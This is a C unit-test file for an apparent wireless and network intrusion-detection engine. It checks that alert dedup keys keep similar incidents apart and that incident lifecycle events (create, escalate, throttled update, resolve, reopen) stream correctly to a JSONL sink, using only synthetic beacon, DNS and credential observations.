static void test_mle_cross_link_cipher_downgrade_fires_once_per_mld(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t mld1[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x01 };
    static const uint8_t mld2[6] = { 0x02, 0xaa, 0x00, 0x00, 0x00, 0x02 };
    memcpy(s.mlds[0].mld_mac, mld1, 6);
    s.mlds[0].cross_link_cipher_downgrade_total = 1;
    s.mlds[0].downgrade_pmf_mismatch = 1;
    memcpy(s.mlds[1].mld_mac, mld2, 6);
    s.mlds[1].cross_link_cipher_downgrade_total = 3;
    s.mlds[1].downgrade_cipher_mismatch = 1;
    s.mld_count = 2;

    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_MLE_CROSS_LINK_CIPHER_DOWNGRADE) n++;
    ASSERT_EQ(n, 2);
}

/* ── Typed dedup keys (#112) ──────────────────────────────────
 *
 * One test per migrated rule: two remote-chosen values that share a
 * long prefix must stay two incidents. Each is mutation-proved by
 * putting that rule's pre-#112 `%.Ns` back, which merges the pair. */

static void test_dga_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Leftmost label trips dga_is_suspicious (entropy + digit
     * density); the two names are identical for their first 50 bytes. */
    const char *base = "xk7qz9vbn3w4.aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    char q1[DNS_NAME_LEN], q2[DNS_NAME_LEN];
    snprintf(q1, sizeof(q1), "%s.one", base);
    snprintf(q2, sizeof(q2), "%s.two", base);
    ASSERT(strncmp(q1, q2, 50) == 0);
    add_dns_query(&s, "192.168.1.20", q1);
    add_dns_query(&s, "192.168.1.20", q2);
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_DGA_DOMAIN), 2);
    int i = find_alert(&s, ALERT_TYPE_DGA_DOMAIN);
    ASSERT(i >= 0);
    if (i >= 0) {
        /* dga:<40 kept>:<16 hex> */
        ASSERT(strncmp(s.alerts[i].key, "dga:xk7qz9vbn3w4.aaa", 20) == 0);
        ASSERT_EQ((int)strlen(s.alerts[i].key), 4 + 40 + 1 + 16);
        ASSERT_EQ(key_colons(s.alerts[i].key), 2);
    }
    /* Re-seen, still two: the key is stable tick to tick. */
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_DGA_DOMAIN), 2);
    alerts_clear();
}

static void test_cleartext_cred_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* The worst case the key must hold: two 45-byte IPv6 literals,
     * a 5-digit port, the longest protocol token, and usernames at the
     * 63-byte field limit that agree for their first 40 bytes. */
    const char *src = "0000:0000:0000:0000:0000:ffff:192.168.100.200";
    const char *dst = "0000:0000:0000:0000:0000:ffff:192.168.100.201";
    char u1[64], u2[64];
    memset(u1, 'u', 63); u1[63] = '\0';
    memcpy(u2, u1, sizeof(u2));
    u1[50] = '1';
    u2[50] = '2';
    add_cred(&s, src, dst, 65535, "HTTP-Basic", u1);
    add_cred(&s, src, dst, 65535, "HTTP-Basic", u2);
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_CLEARTEXT_CRED), 2);
    int i = find_alert(&s, ALERT_TYPE_CLEARTEXT_CRED);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strncmp(s.alerts[i].key,
                       "cred:[0000:0000:0000:0000:0000:ffff:192.168.100.200]:"
                       "[0000:0000:0000:0000:0000:ffff:192.168.100.201]:"
                       "65535:HTTP-Basic:uuuu", 122) == 0);
        ASSERT((int)strlen(s.alerts[i].key) < ALERT_KEY_LEN - 1);
    }
    alerts_clear();
}

static void test_captive_portal_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Two hosts at the field limit that agree for their first 50
     * bytes. ts 0 is "no timestamp", which the rule treats as recent. */
    for (int n = 0; n < 2; n++) {
        cp_event_t *e = &s.cp_events[s.cp_event_count++];
        memset(e, 0, sizeof(*e));
        memset(e->host, 'h', 63);
        e->host[63] = '\0';
        e->host[50] = n ? '2' : '1';
        snprintf(e->src, sizeof(e->src), "192.168.1.30");
        e->kind = CP_KIND_HIJACK;
    }
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_CAPTIVE_PORTAL), 2);
    int i = find_alert(&s, ALERT_TYPE_CAPTIVE_PORTAL);
    ASSERT(i >= 0);
    if (i >= 0) {
        /* portal:<40 kept>:<16 hex>:<kind> */
        ASSERT(strncmp(s.alerts[i].key, "portal:hhhh", 11) == 0);
        ASSERT_EQ((int)strlen(s.alerts[i].key), 6 + 1 + 40 + 1 + 16 + 2);
        ASSERT_EQ(key_colons(s.alerts[i].key), 3);
    }
    alerts_clear();
}

/* Two 32-byte SSIDs — the 802.11 maximum — that differ only in the
 * last byte. Shared by the SSID-keyed rules' key tests. */
static void long_ssid_pair(char a[33], char b[33]) {
    memset(a, 'N', 32); a[32] = '\0';
    memcpy(b, a, 33);
    a[31] = '1';
    b[31] = '2';
}

static void test_sae_psk_split_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    char n1[33], n2[33];
    long_ssid_pair(n1, n2);
    uint8_t a1[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b1[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 2 };
    uint8_t a2[6] = { 0x00, 0x11, 0x22, 0, 0, 3 };
    uint8_t b2[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 4 };
    add_beacon_akm(&s, n1, a1, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, n1, b1, "WPA2", RSN_AKM_PSK);
    add_beacon_akm(&s, n2, a2, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, n2, b2, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_SAE_PSK_SPLIT), 2);
    int i = find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strncmp(s.alerts[i].key, "saesplit:NNNN", 13) == 0);
        ASSERT_EQ((int)strlen(s.alerts[i].key), 8 + 1 + 32 + 1 + 16);
    }
    alerts_clear();
}

/* One downgraded BSSID beaconing two long SSIDs that differ only in
 * the last byte, each beside its own strong AP. Same weak BSSID, so
 * only the SSID component can keep the two findings apart. */
static void test_ssid_confusion_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    char n1[33], n2[33];
    long_ssid_pair(n1, n2);
    uint8_t s1[6]   = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t s2[6]   = {0xaa,0xbb,0xcc,0x00,0x00,0x02};
    uint8_t weak[6] = {0xde,0xad,0xbe,0x00,0x00,0x09};
    add_beacon_rsn(&s, n1, s1,   "WPA3", "GCMP", 2);
    add_beacon_rsn(&s, n1, weak, "WPA2", "CCMP", 0);
    add_beacon_rsn(&s, n2, s2,   "WPA3", "GCMP", 2);
    add_beacon_rsn(&s, n2, weak, "WPA2", "CCMP", 0);
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_SSID_CONFUSION), 2);
    int i = find_alert(&s, ALERT_TYPE_SSID_CONFUSION);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strncmp(s.alerts[i].key, "ssidconf:NNNN", 13) == 0);
        ASSERT(strstr(s.alerts[i].key, ":de:ad:be:00:00:09") != NULL);
        ASSERT_EQ((int)strlen(s.alerts[i].key), 8 + 1 + 32 + 1 + 16 + 18);
    }
    alerts_clear();
}

static void test_twin_chain_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    char n1[33], n2[33];
    long_ssid_pair(n1, n2);
    uint8_t real1[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin1[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    uint8_t real2[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x04};
    uint8_t twin2[6] = {0x11,0x22,0x33,0x44,0x55,0x67};
    add_beacon(&s, n1, real1, "WPA2");
    add_beacon(&s, n1, twin1, "WPA2");
    add_beacon(&s, n2, real2, "WPA2");
    add_beacon(&s, n2, twin2, "WPA2");
    uint8_t c1[6] = {0x99,0x99,0x99,0x99,0x99,0x01};
    uint8_t c2[6] = {0x99,0x99,0x99,0x99,0x99,0x02};
    add_deauth_flood_full(&s, c1, real1, 7, 20);
    add_deauth_flood_full(&s, c2, real2, 7, 20);
    alerts_update(&s);
    int chains = 0, shaped = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        if (strncmp(s.alerts[k].key, "twin-chain:", 11) != 0) continue;
        chains++;
        if (strncmp(s.alerts[k].key, "twin-chain:NNNN", 15) == 0 &&
            (int)strlen(s.alerts[k].key) == 10 + 1 + 32 + 1 + 16) shaped++;
    }
    ASSERT_EQ(chains, 2);
    ASSERT_EQ(shaped, 2);
    alerts_clear();
}

/* Six IPv6 servers, five shared and one differing between two
 * segments. The old comma-joined key ran past ALERT_KEY_LEN after four
 * of them, so the differing sixth never reached it. */
static void test_rogue_dhcp_key_distinguishes_long_prefix_pair(void) {
    alerts_clear();
    sloth_state_t s;
    static const char *shared[5] = {
        "2001:0db8:0000:0000:0000:0000:0000:0001",
        "2001:0db8:0000:0000:0000:0000:0000:0002",
        "2001:0db8:0000:0000:0000:0000:0000:0003",
        "2001:0db8:0000:0000:0000:0000:0000:0004",
        "2001:0db8:0000:0000:0000:0000:0000:0005",
    };
    static const char *last[2] = {
        "2001:0db8:0000:0000:0000:0000:0000:00f1",
        "2001:0db8:0000:0000:0000:0000:0000:00f2",
    };
    for (int set = 0; set < 2; set++) {
        seed_state(&s);
        for (int i = 0; i < 5; i++)
            add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", shared[i], 5);
        add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", last[set], 5);
        alerts_update(&s);
    }
    /* The first segment's incident is still live (not yet expired). */
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_ROGUE_DHCP), 2);
    int i = find_alert(&s, ALERT_TYPE_ROGUE_DHCP);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strncmp(s.alerts[i].key, "rogue_dhcp:6:", 13) == 0);
    alerts_clear();
}

/* Two rotating-MAC groups at one AP whose UUID-Es agree for 15 of 16
 * bytes. The old key carried only the first 8, so they were one
 * finding. */
static void test_wps_pin_brute_key_distinguishes_long_prefix_pair(void) {
    wps_begin(1700000000);
    sloth_state_t s; seed_state(&s);
    for (int g = 0; g < 2; g++) {
        uint8_t uuid[16];
        for (int k = 0; k < 16; k++) uuid[k] = (uint8_t)(0xA0 + k);
        uuid[15] = (uint8_t)(0xE0 + g);
        for (int i = 0; i < WPS_PIN_BRUTE_CYCLES; i++) {
            uint8_t sta[6] = { 0x02, 0x00, 0x00, 0x00, (uint8_t)g, (uint8_t)i };
            wps_cycle(WPSB, sta, uuid, g_wps_wall - 50 + i);
        }
    }
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_WPS_PIN_BRUTE), 2);
    int i = find_alert(&s, ALERT_TYPE_WPS_PIN_BRUTE);
    ASSERT(i >= 0);
    if (i >= 0)
        ASSERT(strncmp(s.alerts[i].key,
                       "wpsbrute-uuid:3c:84:6a:11:22:33:a0a1a2a3a4a5a6a7a8a9aaabacad",
                       60) == 0);
    wps_end();
}

/* ── Incident lifecycle (#98) ─────────────────────────────────
 *
 * These drive the engine through a JSONL file sink and read the stream
 * back, because the whole point of #98 is what a *remote consumer*
 * sees — asserting on s->alerts alone would pass on the very bug the
 * issue reports. Both clocks are the #88 seam, so nothing sleeps and
 * nothing is wall-clock dependent. */

static uint64_t g_lc_mono;
static time_t   g_lc_wall;
static uint64_t lc_mono(void) { return g_lc_mono; }
static time_t   lc_wall(void) { return g_lc_wall; }

static char lc_path[TEST_TMP_MAX];

/* Fresh sink + frozen clocks. Wall starts at a fixed epoch so record
 * timestamps are reproducible. */
static void lc_begin(void) {
    /* Drop the sink *before* clearing: a clear resolves whatever the
     * previous test left in the engine, and those events belong to that
     * test's stream, not this one. */
    jsonl_close();
    alerts_clear();
    int fd = mkstemp(test_tmp_tpl(lc_path, sizeof(lc_path), "sloth_lifecycle_XXXXXX"));
    if (fd >= 0) close(fd);
    unlink(lc_path);              /* jsonl_open recreates it 0600 (#87) */
    ASSERT(jsonl_open(lc_path));
    g_lc_mono = 1000000;
    g_lc_wall = 1700000000;
    sloth_clock_test_set(lc_mono, lc_wall);
}

static void lc_end(void) {
    jsonl_close();
    unlink(lc_path);
    lc_path[strlen(lc_path) - 6] = '\0';
    strcat(lc_path, "XXXXXX");    /* mkstemp needs the template back */
    sloth_clock_test_set(NULL, NULL);
}

/* Advance both clocks together — evidence and duration stay consistent. */
static void lc_advance(long secs) {
    g_lc_mono += (uint64_t)secs * 1000u;
    g_lc_wall += (time_t)secs;
}

/* Whole stream so far. Static buffer: the lifecycle tests emit tens of
 * records, not thousands. */
static const char *lc_stream(void) {
    static char buf[65536];
    buf[0] = '\0';
    FILE *fp = fopen(lc_path, "r");
    if (!fp) return buf;
    size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
    buf[n] = '\0';
    fclose(fp);
    return buf;
}

static int lc_count(const char *needle) {
    const char *p = lc_stream();
    int n = 0;
    for (const char *q = strstr(p, needle); q; q = strstr(q + 1, needle)) n++;
    return n;
}

/* Value of a string field on the first record whose type is `type`.
 * Returns "" when absent. */
static const char *lc_field(const char *type, const char *field) {
    static char out[128];
    static char tbuf[64];
    out[0] = '\0';
    snprintf(tbuf, sizeof(tbuf), "\"type\":\"%s\"", type);
    const char *rec = strstr(lc_stream(), tbuf);
    if (!rec) return out;
    const char *end = strchr(rec, '\n');
    char fbuf[64];
    snprintf(fbuf, sizeof(fbuf), "\"%s\":\"", field);
    const char *f = strstr(rec, fbuf);
    if (!f || (end && f > end)) return out;
    f += strlen(fbuf);
    size_t i = 0;
    while (*f && *f != '"' && i < sizeof(out) - 1) out[i++] = *f++;
    out[i] = '\0';
    return out;
}

/* Seed a fuzzing AP at `score` malformed IEs: 3 = WARN, 5 = CRIT under
 * one dedup key (`mgmtfuzz:<bssid>`), which is the cheapest honest
 * WARN→CRIT escalation the engine has. */
static void lc_seed_fuzz(sloth_state_t *s, const uint8_t bssid[6], int score) {
    seed_state(s);
    add_fuzz_beacon(s, bssid, score, 0, 0);
}

static void test_lifecycle_create_emits_a_create_event(void) {
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x01};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);

    /* Legacy record still goes out on a new key — unchanged for
     * consumers that only know `alert`. */
    ASSERT_EQ(lc_count("\"type\":\"alert\""), 1);
    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 1);
    ASSERT_EQ(lc_count("\"type\":\"alert.update\""), 0);

    const char *iid = lc_field("alert.create", "incident_id");
    ASSERT_EQ((int)strlen(iid), 16);
    /* The legacy record carries the same id, so a consumer can join. */
    ASSERT_STR(lc_field("alert", "incident_id"), iid);

    char want[64];
    snprintf(want, sizeof(want), "\"event_id\":\"%s-0001\"", iid);
    ASSERT(strstr(lc_stream(), want) != NULL);
    ASSERT(strstr(lc_stream(), "\"observations\":1") != NULL);
    ASSERT(strstr(lc_stream(), "\"evaluations\":1") != NULL);
    lc_end();
}

static void test_lifecycle_escalation_emits_an_escalate_event(void) {
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x02};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    const char *iid = lc_field("alert.create", "incident_id");

    /* Same BSSID, more malformed IEs — same key, WARN → CRIT. */
    lc_advance(1);
    lc_seed_fuzz(&s, b, 5);
    alerts_update(&s);

    ASSERT_EQ(lc_count("\"type\":\"alert.escalate\""), 1);
    ASSERT(strstr(lc_stream(), "\"prev_sev\":1") != NULL);
    ASSERT_STR(lc_field("alert.escalate", "incident_id"), iid);
    idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    /* An escalation is not a second alert. */
    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 1);
    lc_end();
}

static void test_lifecycle_unchanged_condition_100_ticks_is_silent(void) {
    /* The counter half of #98: a retained condition re-evaluated for
     * 100 polls is one observation, not 101, and emits nothing. */
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x03};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    int events_after_create = lc_count("\"type\":\"alert.");
    ASSERT_EQ(events_after_create, 1);

    for (int i = 0; i < 100; i++) {
        lc_advance(1);
        alerts_update(&s);
    }
    int idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].observations, 1);
    ASSERT_EQ((int)s.alerts[idx].evaluations, 101);
    /* `count` keeps its old value so existing consumers see no change. */
    ASSERT_EQ(s.alerts[idx].count, 101);
    ASSERT_EQ(lc_count("\"type\":\"alert."), 1);
    ASSERT_EQ(lc_count("\"type\":\"alert\""), 1);
    lc_end();
}

static void test_lifecycle_resolve_fires_once_and_only_once(void) {
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x04};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    const char *iid = lc_field("alert.create", "incident_id");
    char iid_copy[32];
    snprintf(iid_copy, sizeof(iid_copy), "%s", iid);

    /* Condition gone: the rule stops asserting it. Just under the
     * quiet period, nothing has resolved. */
    sloth_state_t empty; seed_state(&empty);
    lc_advance(ALERT_RESOLVE_AFTER_S - 1);
    alerts_update(&empty);
    ASSERT_EQ(lc_count("\"type\":\"alert.resolve\""), 0);

    lc_advance(2);
    alerts_update(&empty);
    ASSERT_EQ(lc_count("\"type\":\"alert.resolve\""), 1);
    ASSERT(strstr(lc_stream(), "\"reason\":\"expired\"") != NULL);
    ASSERT_STR(lc_field("alert.resolve", "incident_id"), iid_copy);

    /* Further sweeps must not re-resolve it. */
    for (int i = 0; i < 5; i++) {
        lc_advance(ALERT_RESOLVE_AFTER_S);
        alerts_update(&empty);
    }
    ASSERT_EQ(lc_count("\"type\":\"alert.resolve\""), 1);

    /* The operator's history is untouched — a resolved incident stays
     * in the view. */
    ASSERT(find_alert(&empty, ALERT_TYPE_MGMT_FUZZ) >= 0);
    lc_end();
}

static void test_lifecycle_recurrence_after_resolve_is_a_new_incident(void) {
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x05};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    char first[32];
    snprintf(first, sizeof(first), "%s", lc_field("alert.create", "incident_id"));

    sloth_state_t empty; seed_state(&empty);
    lc_advance(ALERT_RESOLVE_AFTER_S + 1);
    alerts_update(&empty);
    ASSERT_EQ(lc_count("\"type\":\"alert.resolve\""), 1);

    /* Same key fires again — a new incident, not a resurrection. */
    lc_advance(1);
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 2);
    int idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT(strcmp(s.alerts[idx].incident_id, first) != 0);
    ASSERT_EQ((int)s.alerts[idx].evaluations, 1);
    ASSERT_EQ((int)s.alerts[idx].observations, 1);
    /* One engine slot per key, still. */
    int seen = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_MGMT_FUZZ) seen++;
    ASSERT_EQ(seen, 1);
    lc_end();
}

/* `reopen_count` (#112) is on the wire, not only in the struct: the
 * first create omits it (0), the re-open's create carries 1. Asserted
 * on the stream because a consumer counting incidents per key reads
 * the stream. */
static void test_lifecycle_reopen_count_on_the_second_create(void) {
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x0a};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 1);
    ASSERT_EQ(lc_count("\"reopen_count\""), 0);

    sloth_state_t empty; seed_state(&empty);
    lc_advance(ALERT_RESOLVE_AFTER_S + 1);
    alerts_update(&empty);
    lc_advance(1);
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 2);
    ASSERT_EQ(lc_count("\"reopen_count\":1"), 1);
    /* On the second create, not on the resolve of the first. */
    const char *st = lc_stream();
    const char *second = strstr(st, "\"type\":\"alert.create\"");
    if (second) second = strstr(second + 1, "\"type\":\"alert.create\"");
    ASSERT(second != NULL);
    if (second) {
        const char *eol = strchr(second, '\n');
        const char *rc  = strstr(second, "\"reopen_count\":1");
        ASSERT(rc != NULL && (!eol || rc < eol));
    }
    lc_end();
}

static void test_lifecycle_event_ids_are_unique_and_ordered(void) {
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x06};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);
    char iid[32];
    snprintf(iid, sizeof(iid), "%s", lc_field("alert.create", "incident_id"));

    lc_advance(1);
    lc_seed_fuzz(&s, b, 5);
    alerts_update(&s);                      /* escalate */

    sloth_state_t empty; seed_state(&empty);
    lc_advance(ALERT_RESOLVE_AFTER_S + 1);
    alerts_update(&empty);                  /* resolve */

    /* Per-incident sequence: create 0001, escalate 0002, resolve 0003 —
     * unique, and in emission order. */
    char want[64];
    for (int n = 1; n <= 3; n++) {
        snprintf(want, sizeof(want), "\"event_id\":\"%s-%04d\"", iid, n);
        ASSERT_EQ(lc_count(want), 1);
    }
    snprintf(want, sizeof(want), "\"event_id\":\"%s-0004\"", iid);
    ASSERT_EQ(lc_count(want), 0);
    /* incident_id is stable across the whole lifecycle. */
    snprintf(want, sizeof(want), "\"incident_id\":\"%s\"", iid);
    ASSERT_EQ(lc_count(want), 4);   /* legacy alert + create + escalate + resolve */
    lc_end();
}

static void test_lifecycle_update_is_throttled_not_per_poll(void) {
    /* A detail that re-renders every poll must not become an event
     * every poll. The floor is ALERT_UPDATE_MIN_S. */
    lc_begin();
    sloth_state_t s;
    uint8_t b[6] = {0x02,0x98,0x00,0x00,0x00,0x07};
    lc_seed_fuzz(&s, b, 3);
    alerts_update(&s);

    /* 30 polls, evidence changing each time, all inside one floor.
     * The defect kind alternates rather than the score: since #173 the
     * MGMT_FUZZ detail reports which kinds are present and a rate band,
     * not the raw counters, so a score of 3 and of 4 render alike. */
    for (int i = 0; i < 30; i++) {
        lc_advance(1);
        seed_state(&s);                      /* detail flips, sev stays WARN */
        if (i % 2) add_fuzz_beacon(&s, b, 0, 3, 0);
        else       add_fuzz_beacon(&s, b, 3, 0, 0);
        alerts_update(&s);
    }
    ASSERT_EQ(lc_count("\"type\":\"alert.update\""), 0);

    /* Past the floor, exactly one update carries the current evidence. */
    lc_advance(ALERT_UPDATE_MIN_S);
    seed_state(&s);
    add_fuzz_beacon(&s, b, 0, 3, 0);
    alerts_update(&s);
    ASSERT_EQ(lc_count("\"type\":\"alert.update\""), 1);
    ASSERT_EQ(lc_count("\"type\":\"alert.escalate\""), 0);
    /* Observations counted the changes the throttle suppressed. */
    int idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT(s.alerts[idx].observations > 1);
    lc_end();
}

/* #105 review: SURV_DNS and SURV_CLOUD_SNI fold many names into one
 * key per host and vendor. With the row's own name in the detail, two
 * names in the ring flip the signature between fires within a tick,
 * and every ALERT_UPDATE_MIN_S an alert.update goes out for evidence
 * that never moved. Measured through the sink, three floors long.
 * Seen red (alert.update > 0) with the rules' detail fed the row's
 * name instead of the representative one. */
static void test_lifecycle_surv_two_names_do_not_churn_updates(void) {
    lc_begin();
    sloth_state_t s; seed_state(&s);
    const char *q[2] = { "relay.prod-us-ohio.control.verkada.com",
                         "api.control.verkada.com" };
    for (int k = 0; k < 2; k++) {
        dns_log_entry_t *e = &s.dns_log[s.dns_log_count++];
        memset(e, 0, sizeof(*e));
        snprintf(e->src, sizeof(e->src), "10.0.0.5");
        snprintf(e->qname, sizeof(e->qname), "%s", q[k]);
        snprintf(e->qtype, sizeof(e->qtype), "A");
        e->ts = g_lc_wall;
    }
    const char *h[2] = { "a2.evidence.com", "a1.evidence.com" };
    for (int k = 0; k < 2; k++) {
        tls_log_entry_t *t = &s.tls_log[s.tls_log_count++];
        memset(t, 0, sizeof(*t));
        snprintf(t->src, sizeof(t->src), "10.0.0.5");
        snprintf(t->dst, sizeof(t->dst), "203.0.113.9");
        snprintf(t->host, sizeof(t->host), "%s", h[k]);
        snprintf(t->tls_ver, sizeof(t->tls_ver), "TLS 1.3");
        t->ts = g_lc_wall;
    }
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SURV_DNS) >= 0);
    ASSERT(find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI) >= 0);
    for (int r = 0; r < 3; r++) {
        lc_advance(ALERT_UPDATE_MIN_S + 1);
        alerts_update(&s);
    }
    ASSERT_EQ(lc_count("\"type\":\"alert.update\""), 0);
    int d = find_alert(&s, ALERT_TYPE_SURV_DNS);
    int t = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    if (d >= 0) ASSERT_EQ((int)s.alerts[d].observations, 1);
    if (t >= 0) ASSERT_EQ((int)s.alerts[t].observations, 1);
    lc_end();
}

static void test_lifecycle_distinct_keys_are_distinct_incidents(void) {
    /* Two fuzzing BSSIDs — two keys, two incidents, two ids. The
     * lifecycle layer never merges across keys, which is what makes it
     * correct the moment #89 re-keys the twin rules. */
    lc_begin();
    sloth_state_t s; seed_state(&s);
    uint8_t b1[6] = {0x02,0x98,0x00,0x00,0x00,0x08};
    uint8_t b2[6] = {0x02,0x98,0x00,0x00,0x00,0x09};
    add_fuzz_beacon(&s, b1, 3, 0, 0);
    add_fuzz_beacon(&s, b2, 3, 0, 0);
    alerts_update(&s);

    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 2);
    int n = 0;
    const char *a = NULL, *bb = NULL;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_MGMT_FUZZ) continue;
        if (n == 0) a = s.alerts[k].incident_id;
        else        bb = s.alerts[k].incident_id;
        n++;
    }
    ASSERT_EQ(n, 2);
    ASSERT(a && bb && strcmp(a, bb) != 0);
    lc_end();
}

static void test_lifecycle_two_twin_pairs_one_ssid_are_two_incidents(void) {
    /* #98's third regression: two distinct twin pairs sharing one SSID
     * are two incidents. It was not satisfiable when #98 landed — the
     * rule keyed on `twin:<ssid>` alone, so both pairs collapsed onto
     * one key before the lifecycle layer ever saw them — and #98 left
     * this test asserting the broken count (1) with a note that #89
     * should flip it deliberately. #89's canonical pair key is that
     * change, so the assertion is flipped here as intended. */
    lc_begin();
    sloth_state_t s; seed_state(&s);
    uint8_t real1[6]  = {0x02,0x99,0x00,0x00,0x00,0x01};
    uint8_t rogue1[6] = {0x02,0x99,0x00,0x00,0x00,0x02};
    uint8_t real2[6]  = {0x02,0x99,0x00,0x00,0x00,0x03};
    uint8_t rogue2[6] = {0x02,0x99,0x00,0x00,0x00,0x04};
    add_beacon(&s, "TWINNED", real1,  "WPA2");
    add_beacon(&s, "TWINNED", rogue1, "OPEN");
    add_beacon(&s, "TWINNED", real2,  "WPA2");
    add_beacon(&s, "TWINNED", rogue2, "OPEN");
    alerts_update(&s);

    int twins = 0;
    const char *id1 = NULL, *id2 = NULL;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        if (!id1) id1 = s.alerts[k].incident_id;
        else      id2 = s.alerts[k].incident_id;
        twins++;
    }
    ASSERT_EQ(twins, 2);
    ASSERT(id1 && id2 && strcmp(id1, id2) != 0);
    ASSERT_EQ(lc_count("\"type\":\"alert.create\""), 2);
    lc_end();
}

/* ── Spectrum-management elements absent on 5 GHz (#101 slice 3) ── */

/* add_beacon() memsets the entry, so every field this rule reads —
 * first_seen, phy, channel_source and the whole reg envelope — starts
 * at the "says nothing" value. Each case below sets exactly the ones it
 * is about. Returns the entry so a case can reach the reg flags. */
static beacon_ap_t *add_reg_ap(sloth_state_t *s, const char *ssid,
                               const uint8_t bssid[6], int channel,
                               uint8_t ch_src, const char *phy,
                               long observed_s) {
    add_beacon(s, ssid, bssid, "WPA2");
    beacon_ap_t *a = &s->beacon_aps[s->beacon_count - 1];
    a->channel        = channel;
    a->channel_source = ch_src;
    snprintf(a->phy, sizeof(a->phy), "%s", phy);
    a->first_seen     = time(NULL) - observed_s;
    /* Enough beacons to clear TPC_ABSENT_MIN_BEACONS by default, so a
       case that is not about the beacon floor does not have to think
       about it. The two cases that ARE about it set this themselves.
       Age alone used to be the whole floor; review showed one beacon
       plus sixty seconds of silence satisfied it. */
    a->frame_count    = TPC_ABSENT_MIN_BEACONS;
    return a;
